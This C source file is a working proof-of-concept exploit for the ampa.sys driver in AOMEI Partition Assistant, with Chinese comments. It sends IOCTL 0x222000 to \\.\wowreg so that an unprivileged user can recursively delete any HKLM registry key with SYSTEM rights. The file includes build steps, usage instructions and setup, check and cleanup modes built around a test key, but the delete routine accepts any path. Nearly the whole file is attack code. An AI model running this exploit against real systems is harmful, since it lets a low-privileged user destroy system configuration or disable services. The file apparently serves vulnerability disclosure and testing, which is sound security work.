/*
 * ampa_wowreg_poc.c
 *
 * AOMEI Partition Assistant (分区助手) 内置内核驱动 ampa.sys
 * 设备 \\.\wowreg 的 IOCTL 0x222000 允许普通用户以 SYSTEM 权限
 * 递归删除任意 HKLM 注册表项。
 *
 * 编译 (x64)：
 *   x86_64-w64-mingw32-gcc -O2 -municode -o ampa_wowreg_poc.exe ampa_wowreg_poc.c
 *
 * 用法（四步，前两步用管理员，第 2 步请用普通用户账户执行）：
 *
 *   1) 管理员执行      ampa_wowreg_poc.exe /setup
 *        在 HKLM\SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 下建立一个测试键
 *        （含子键 Parameters），并打印它的存在性。普通用户没有权限建这个键。
 *
 *   2) 普通用户执行    ampa_wowreg_poc.exe \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
 *        走 \\.\wowreg 的 IOCTL 0x222000 让驱动去删。
 *
 *   3) 管理员执行      ampa_wowreg_poc.exe /check
 *        确认键是否已被删除。
 *
 *   4) 管理员执行      ampa_wowreg_poc.exe /clean
 *        清理。
 *
 *   对照（证明普通用户自己删不掉）：
 *        普通用户执行  ampa_wowreg_poc.exe /direct \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
 *        预期 RegDeleteKey 返回 5 (ACCESS_DENIED)。
 *
 * 注意：驱动服务 ampa 必须是运行状态（sc start ampa），否则打不开设备。
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdio.h>
#include <stdarg.h>
#include <wchar.h>

#define IOCTL_WOWREG_DELETE  0x222000
#define TEST_KEY             L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest"
#define TEST_SUBKEY          L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest\\Parameters"
#define LOG_PATH             L"ampa_wowreg_poc.log"

static FILE *g_log;

static void logw(const wchar_t *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfwprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static HANDLE open_wowreg(void)
{
    HANDLE h = CreateFileW(L"\\\\.\\wowreg",
                           GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE)
        logw(L"[!] 打开 \\\\.\\wowreg 失败，err=%lu（驱动没加载就先 sc start ampa）\n",
                GetLastError());
    return h;
}

static BOOL key_exists(PCWSTR path)
{
    HKEY k = NULL;
    LONG r = RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ, &k);
    if (k) RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

/* /setup —— 需要管理员 */
static int do_setup(void)
{
    HKEY k = NULL;
    DWORD disp = 0;
    LONG r = RegCreateKeyExW(HKEY_LOCAL_MACHINE, TEST_SUBKEY, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &k, &disp);
    if (r != ERROR_SUCCESS) {
        logw(L"[!] 建子键失败 rc=%ld（/setup 需要管理员权限）\n", r);
        return 1;
    }
    RegSetValueExW(k, L"poc", 0, REG_SZ, (const BYTE *)L"marker", sizeof(L"marker"));
    RegCloseKey(k);

    r = RegCreateKeyExW(HKEY_LOCAL_MACHINE, TEST_KEY, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &k, &disp);
    if (r != ERROR_SUCCESS) {
        logw(L"[!] 建根键失败 rc=%ld\n", r);
        return 1;
    }
    RegSetValueExW(k, L"ImagePath", 0, REG_SZ,
                   (const BYTE *)L"C:\\nonexistent.exe", sizeof(L"C:\\nonexistent.exe"));
    RegCloseKey(k);

    logw(L"[+] 测试键已建立\n");
    logw(L"    %ls 存在 = %d\n", TEST_KEY, key_exists(TEST_KEY));
    logw(L"    %ls 存在 = %d\n", TEST_SUBKEY, key_exists(TEST_SUBKEY));
    logw(L"[i] 现在切到普通用户执行：ampa_wowreg_poc.exe \\%ls\n", TEST_KEY);
    return 0;
}

/* /check */
static int do_check(void)
{
    logw(L"[i] %ls 存在 = %d\n", TEST_KEY, key_exists(TEST_KEY));
    logw(L"[i] %ls 存在 = %d\n", TEST_SUBKEY, key_exists(TEST_SUBKEY));
    return 0;
}

/* /clean —— 需要管理员 */
static int do_clean(void)
{
    LONG r1 = RegDeleteKeyW(HKEY_LOCAL_MACHINE, TEST_SUBKEY);
    LONG r2 = RegDeleteKeyW(HKEY_LOCAL_MACHINE, TEST_KEY);
    logw(L"[i] 清理: sub rc=%ld root rc=%ld; 现在 存在=%d\n",
            r1, r2, key_exists(TEST_KEY));
    return 0;
}

/* /direct <path> —— 用调用者自己的令牌直连删，作为对照 */
static int do_direct(PCWSTR path)
{
    LONG r = RegDeleteKeyW(HKEY_LOCAL_MACHINE, path);
    logw(L"[对照] RegDeleteKey(HKLM, \"%ls\") = %ld%ls\n",
            path, r, (r == 5) ? L"  (5 = ACCESS_DENIED，普通用户删不掉)" : L"");
    logw(L"[对照] 之后 存在 = %d\n", key_exists(path));
    return 0;
}

/* 主路径：经 \\.\wowreg 的 IOCTL 0x222000 让驱动删 */
static int do_delete(PCWSTR path)
{
    HANDLE h = open_wowreg();
    if (h == INVALID_HANDLE_VALUE) return 1;

    WCHAR buf[1024];
    ZeroMemory(buf, sizeof(buf));
    wcsncpy(buf, path, 1000);
    DWORD inlen = (DWORD)((wcslen(buf) + 1) * sizeof(WCHAR));

    DWORD ret = 0;
    SetLastError(0);
    BOOL ok = DeviceIoControl(h, IOCTL_WOWREG_DELETE, buf, inlen,
                              buf, sizeof(buf), &ret, NULL);
    logw(L"[*] DeviceIoControl(0x%06X, path=\"%ls\") ok=%d err=%lu\n",
            IOCTL_WOWREG_DELETE, path, ok, GetLastError());
    CloseHandle(h);

    logw(L"[*] 之后 %ls 存在 = %d\n", path, key_exists(path));
    return ok ? 0 : 1;
}

int wmain(int argc, wchar_t **argv)
{
    WCHAR logpath[MAX_PATH];
    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    WCHAR *slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"ampa_wowreg_poc.log");
    else wcscpy(logpath, LOG_PATH);
    g_log = _wfopen(logpath, L"a, ccs=UTF-8");
    logw(L"\n=== AOMEI ampa.sys \\\\.\\wowreg 任意 HKLM 注册表项删除 PoC ===\n");
    if (argc < 2) {
        logw(L"用法:\n");
        logw(L"  %ls /setup                                 (管理员)\n", argv[0]);
        logw(L"  %ls \\SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest   (普通用户)\n", argv[0]);
        logw(L"  %ls /check                                 (任意用户)\n", argv[0]);
        logw(L"  %ls /clean                                 (管理员)\n", argv[0]);
        logw(L"  %ls /direct <path>                         对照\n", argv[0]);
        return 2;
    }
    if (!wcscmp(argv[1], L"/setup"))  return do_setup();
    if (!wcscmp(argv[1], L"/check"))  return do_check();
    if (!wcscmp(argv[1], L"/clean"))  return do_clean();
    if (!wcscmp(argv[1], L"/direct")) return do_direct(argc > 2 ? argv[2] : TEST_KEY);

    /* 去掉可能的前导反斜杠（驱动会自己拼 \Registry\Machine） */
    PCWSTR p = argv[1];
    while (*p == L'\\') p++;
    return do_delete(p);
}
